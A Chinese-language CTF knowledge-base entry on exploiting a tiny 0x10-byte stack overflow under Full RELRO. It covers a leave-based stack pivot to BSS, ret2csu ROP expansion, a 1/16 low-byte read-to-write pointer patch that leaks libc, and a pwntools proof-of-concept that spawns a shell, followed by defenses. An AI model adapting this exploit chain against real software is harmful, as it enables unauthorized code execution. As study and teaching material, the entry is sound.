---
id: binary-pwn-rop-tiny-overflow-pivot-bss-pointer-patch-low2-leak
title: 0x10 栈溢出可用空间不足：leave 栈迁移到 BSS 扩 ROP，借 init_array 辅助函数把 read 地址搬进 BSS，清高位后低 2 字节改 write 泄 libc
type: scenario
domain: binary
path: binary/pwn/rop
technique: tiny-overflow-stack-pivot-bss-pointer-highbyte-fix-low2-read-to-write-leak
tags:
- pwn
- rop
- ret2csu
- stack-pivot
- bss
- partial-overwrite
- full-relro
- libc-leak
- x86-64
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1129
  verified_at: '2026-12-13T07:21:27+08:00'
  notes: 已通读原文全文并核对EXP；0x10溢出两次leave迁BSS、init_array辅助函数写read加0xFFFF高位、两次2字节read清高位改低2字节、CSU call指针泄libc与原文一致；已修正main加4为序言后指令而非read之后；dedup_review理由成立
url: /docs/binary/pwn/rop/binary-pwn-rop-tiny-overflow-pivot-bss-pointer-patch-low2-leak/
draft: false
kb_aliases:
- 栈风水
- 0x10 栈溢出栈迁移
- BSS 扩展 ROP 空间
- 高位清零指针修补
- read 改 write 1/16
- init_array 指针搬运辅助函数
---

## 一句话结论

当 64 位非 PIE 程序的栈溢出只多出 0x10 字节（刚够覆盖 saved rbp + 返回地址）、又因 Full RELRO 且无任何输出函数无法直接泄露时，可以先用 `leave` 把栈迁移到 BSS 并在那里用 ret2csu 调 `read` 扩展 ROP 空间，再利用 `init_array` 里一个把 `read` 运行时地址搬进 BSS 的辅助函数（写入值高 16 位是 0xFFFF），分两次 2 字节 `read` 清掉高 16 位、把低 2 字节改成 `write` 的偏移（1/16 概率），最后经 CSU 以内存指针调用 `write(1, read@got, 8)` 泄露 libc 并转 ret2libc。

## 原理

- 溢出空间计算：`main` 里 `char buf[0xA0]`，`read(0, buf, 0xB0)` 只多写 0x10 字节，恰好覆盖 saved rbp 与返回地址；没有空间摆长 ROP。解法是栈迁移：第一次溢出把 saved rbp 改为 `bss+0xA0`、返回地址改为 `main+4`（`main` 序言 `push rbp; mov rbp, rsp` 之后的第一条指令；跳过序言后 `rbp` 保持攻击者经 `leave` 装入的 `bss+0xA0`，于是再次执行 `read` 时缓冲区 `rbp-0xA0` 恰好落在 BSS）；这次读入的载荷在偏移 0xA0 处写 `p64(bss-8)` + `p64(leave)`，两次 `leave` 后 `rsp` 落到 BSS 上的 ROP 链起点。
- 扩空间技巧：第一段 BSS 上的 ROP 只放一个 CSU 调用 `read(0, bss+0x78, 0x1000)`。CSU gadget 的收尾是 `add rsp,8; pop×6; ret`，正常情况下 `ret` 会吃掉还没写入的填充；但 `read` 在 `call` 期间已经把新一版 ROP 链写到 `bss+0x78`（正好是收尾 `ret` 将取指的位置），所以返回后直接接着执行新链，等效于用一次 `read` 把可用 ROP 空间扩到 0x1000。
- Full RELRO 使 GOT 只读，程序又没有导入 write/puts 等输出函数，因此不能改 GOT、也没有现成泄露。程序 `init_array` 中的辅助函数 `sub_4004F7` 提供了“指针搬运”原语：它从 GOT/全局指针取出 `read` 的运行时地址，加上常量 `0xFFFF000000000000` 后写到 BSS 的 `num`（等价于减 2^48 回绕），结果是 `0xFFFF_xxxx_xxxx_xxxx`——高 16 位变成 0xFFFF，低 48 位仍是 `read` 地址。
- 修补指针：用 CSU 调 `read(0, num+6, 2)` 写入 `\x00\x00` 清掉高 16 位的 0xFFFF，得到规范的 `read` 地址；再调 `read(0, num, 2)` 用目标 libc 中 `write` 的低 16 位偏移覆盖最低 2 字节，把该指针改成 `write`。`read`/`write` 在 libc 里相距不到一页，低 16 位只取决于 libc 基址的低 16 位页号（页对齐只有 16 种可能），固定写一个偏移命中率 1/16，失败重连重试。
- 泄露与收尾：CSU 的 `call qword ptr [r12+rbx*8]` 可直接以 BSS 中的指针为目标，令 r12=`num`、rdi=1、rsi=`read@got`、rdx=8，即调用 `write(1, read@got, 8)`，接收 8 字节算出 libc 基址；再用一次 CSU `read` 把 `pop rdi + /bin/sh + system` 的 ROP 读入预定位置执行，`cat flag`。
- 本质：在“溢出空间不足 + Full RELRO + 无输出函数”三重约束下，用栈迁移换空间、用程序自带指针搬运函数换可写指针、用 1/16 低位爆破换输出函数，把不可利用的局面拼成完整泄露链。

## 触发条件

- 64 位 ELF：Full RELRO、NX、无 canary、非 PIE；栈溢出只多出很少字节（本例 0x10）。
- 程序内存在 ret2csu 段（`pop rbx/rbp/r12/r13/r14/r15` + `call [r12+rbx*8]`）或等价的“从内存取函数指针调用”gadget。
- 程序内存在把某个 libc 函数运行时地址写入可写内存的辅助函数（如 `init_array` 构造器），即使写入值带有被混淆/回绕的高位，也可用短 `read` 修正。
- 目标 libc 版本已知，`read` 与 `write`（或其它输出函数）在同一 64KB 窗口内，允许 1/16 概率重试。
- BSS 地址固定且可写（非 PIE），可把栈迁移过去。

## 利用步骤

1. 逆向量化：确认保护组合与溢出偏移（0xA0 填充 + saved rbp + RIP），记录 `bss`、`main+4`、`leave`、CSU 前后端地址、`read@got`、辅助函数与 `num` 地址。
2. 第一次溢出：`0xA0*b'a' + p64(bss+0xA0) + p64(main+4)`，把栈帧迁到 BSS 并重入 `read`。
3. 第二次读入：BSS 上放一个 CSU `read(0, bss+0x78, 0x1000)`，末尾 `p64(bss-8) + p64(leave)`；随后发送完整 ROP，让其覆盖 CSU 收尾后的执行位置。
4. 完整链先调辅助函数：`p64(fun2)` 把带 0xFFFF 高位的 `read` 地址写到 `num`；然后 CSU `read(0, num+6, 2)` 发 `\x00\x00`，CSU `read(0, num, 2)` 发 `write` 的低 2 字节。
5. CSU 以 `r12=num, rdi=1, rsi=read@got, rdx=8` 调用被改写的指针，收 8 字节泄露，`libc = leak - libc.sym['read']`。
6. 最后 CSU 调 `read` 把 `pop rdi + /bin/sh + system` 写到链尾的预定地址：该读入覆盖 CSU epilogue 将要弹栈的位置，收尾 `ret` 直接落进这条小链，进 shell；若第 5 步无输出说明 1/16 未命中，重连重试。

## PoC

```python
from pwn import *
context.arch = 'amd64'
# 关键常量（示例，按目标二进制替换）
leave = 0x400669; main_after_read = 0x400644
bss = 0x601E00; read_got = 0x600FE8
fun2 = 0x4004F7          # init_array 辅助函数：num = read_ptr + 0xFFFF000000000000
num = 0x606E40           # 辅助函数写入的 BSS 指针槽
csu_pop = 0x4006CA; csu_call = 0x4006B0

def csu(fun, rdi, rsi, rdx):
    return p64(csu_pop)+p64(0)+p64(1)+p64(fun)+p64(rdi)+p64(rsi)+p64(rdx)+p64(csu_call)+p64(0)*7

# 1) 0x10 溢出：迁移到 BSS 并重入 read
p.send(b'a'*0xA0 + p64(bss+0xA0) + p64(main_after_read))
# 2) 第二段：扩空间后链路（read 覆盖收尾处）
stage1 = csu(read_got, 0, bss+0x78, 0x1000).ljust(0xA0, b'\x00') + p64(bss-8) + p64(leave)
p.send(stage1)
rop  = p64(fun2)                                   # 把 read 地址写入 num（高位为 0xFFFF）
rop += csu(read_got, 0, num+6, 2)                  # 发 \x00\x00 清高 16 位
rop += csu(read_got, 0, num, 2)                    # 发 write 低 2 字节（1/16）
rop += csu(num, 1, read_got, 8)                    # call [num] -> write(1, read@got, 8)
rop += csu(read_got, 0, 0x602020, 0x100)           # 收尾 ROP 写到 CSU 弹栈落点附近
p.send(rop.ljust(0x1000, b'\x00'))
p.send(b'\x00\x00'); p.send(p16(0x9870))           # 高 16 位清零 + read→write 低位
libc_base = u64(p.recv(8)) - libc.sym['read']
# 3) 收尾 read 用 pop rdi + /bin/sh + system 覆盖 CSU 尾部的弹栈落点
p.send((p64(pop_rdi)+p64(libc_base+next(libc.search(b'/bin/sh')))
        +p64(libc_base+libc.sym['system'])).ljust(0x100, b'\x00'))
```

```text
# 说明：0x9870 为目标 libc 中 write 的低 16 位；1/16 命中，未命中重连。
```

## 变体与关联

- 若没有辅助函数搬指针，可用任意读原语直接读 GOT、或把 `read@got` 经 CSU `read` 读到 BSS（前提是有“先写入再调用”的空间）。
- 低 2 字节覆盖目标可换成 `syscall` gadget、`puts`、`system` 等同一窗口内的函数；也可只覆盖 1 字节（命中率 1/256，覆盖范围更小）。
- 关联：[[binary-pwn-rop-full-relro-bss-got-pointer-copy-low2-read-to-write-leak]]（同为 Full RELRO 下 BSS 指针 + 低 2 字节 read→write 泄露，但该题溢出空间充足、用“解引用复制”辅助函数；本条强调 0x10 溢出必须栈迁移、且辅助函数写入的高 16 位需先清零）、[[binary-pwn-fini-array-loop-leave-ret-pivot-rop]]（leave-ret 栈迁移）、[[binary-pwn-rop-magic-gadget-csu-bss-write-orw-no-libc-leak]]（不回主函数的 BSS 加写方向）。
- 边界：溢出空间足够或存在输出函数时不需要本条复杂链；辅助函数写入值的混淆方式不同（异或、加固定常量等）时需相应修正；非同一 libc 或 read/write 跨 64KB 窗口时低 2 字节方案不成立。

## 检测与防御

- 出题/加固：开启 PIE（BSS/代码地址随机化）、Canary、NX，Full RELRO 之外去掉“把 GOT 值写入可写内存”的辅助函数与 ret2csu 段（或用 CET/影子栈缓解 ROP）。
- 防御：不要把 libc 指针搬运到 BSS 的构造器留在二进制里；避免提供 `call [mem]` 型 gadget；GOT 只读与无输出函数并不能阻止“先搬指针再低位改写”。
- 检测（CTF/研究环境）：崩溃栈中出现 BSS 地址作为 rbp/r12、连续多轮从同一入口重入 `read`、对 BSS 中 libc 指针的 2 字节写入、以及随后对 GOT 的输出尝试。
